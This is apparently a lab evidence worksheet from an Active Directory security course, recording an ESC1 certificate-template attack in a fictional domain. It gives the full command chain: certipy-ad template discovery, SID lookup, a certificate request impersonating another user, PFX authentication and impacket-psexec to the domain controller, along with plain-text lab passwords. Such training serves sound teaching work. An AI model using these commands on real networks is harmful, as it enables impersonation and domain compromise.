---
id: M10-ESC1-EVIDENCE-RECORD
title: M10 ESC1 Evidence Record
type: exercise-file
status: in-review
version: "0.9.0"
owner: TCOD
audience: [cadre, student]
export: include
last_reviewed: 2026-08-07
tags: [evidence, active-directory, ad-cs, esc1]
module: M10
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M10 ESC1 Evidence Record

> [!danger]
> Do not paste private keys, PFX contents, certificate blobs, tickets, tokens, hashes, passwords, or reusable authentication material into this record.

## Evidence Table

| Evidence field                              | Student entry                                                                                                                                                                                                                                                                                                                                       |
| ------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Date / time                                 |                                                                                                                                                                                                                                                                                                                                                     |
| Source system                               |                                                                                                                                                                                                                                                                                                                                                     |
| Requester                                   | `m10.certuser`                                                                                                                                                                                                                                                                                                                                      |
| Certificate template                        | `CODEC-M10-UserAuth`                                                                                                                                                                                                                                                                                                                                |
| Requested identity                          | `g.fring` or instructor-approved identity                                                                                                                                                                                                                                                                                                           |
| Validation target                           | Instructor-approved LAB-03 target                                                                                                                                                                                                                                                                                                                   |
| Command used for finding certificate        | `certipy-ad find -u m10.certuser@lospollos.local -p 'P@ssw0rd123!' -target 10.10.10.10 -vulnerable`                                                                                                                                                                                                                                                 |
| Command used to find SID                    | `nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p "Password1" --get-sid`                                                                                                                                                                                                                                                                       |
| Command used to find RID                    | `impacket-samrdump lospollos.local/m10.certuser:'P@ssw0rd123!'@10.10.10.10`                                                                                                                                                                                                                                                                         |
| Command used for certificate request        | `certipy-ad req \<br>  -u m10.certuser@lospollos.local \<br>  -p 'P@ssw0rd123!' \<br>  -dc-ip 10.10.10.10 \<br>  -target 10.10.10.10 \<br>  -ca lospollos-HERMANOS-DC-CA \<br>  -template CODEC-M10-UserAuth \<br>  -upn g.fring@lospollos.local \<br>  -sid S-1-5-21-2146669661-3929778639-2536249391-1103 \<br>  -dynamic-endpoint \<br>  -debug` |
| Command used for certificate authentication | `certipy-ad auth -pfx g.fring.pfx -dc-ip 10.10.10.10`                                                                                                                                                                                                                                                                                               |
| Commands used for approved validation       | `export KRB5CCNAME=g.fring.ccache                                                   <br>impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local<br><br>nxc ldap 10.10.10.10 -u g.fring --pfx-cert g.fring.pfx `                                                                                                                  |
| Sensitive artifact reference                | File path or workflow reference only                                                                                                                                                                                                                                                                                                                |
| Result                                      | Success / failure / controlled partial result                                                                                                                                                                                                                                                                                                       |
| Identity-context evidence                   |                                                                                                                                                                                                                                                                                                                                                     |
| Interpretation                              |                                                                                                                                                                                                                                                                                                                                                     |
| Stop note                                   | No further action was taken after the approved validation action.                                                                                                                                                                                                                                                                                   |

## Required Interpretation

Answer in one or two sentences:

```text
m10.certuser was able to obtain authentication material for g.fring through a misconfigured certificate template, without knowing or cracking g.fring's password.
```

Adjust the sentence only if the instructor approved a comparison identity or if the practical resulted in a controlled partial result.
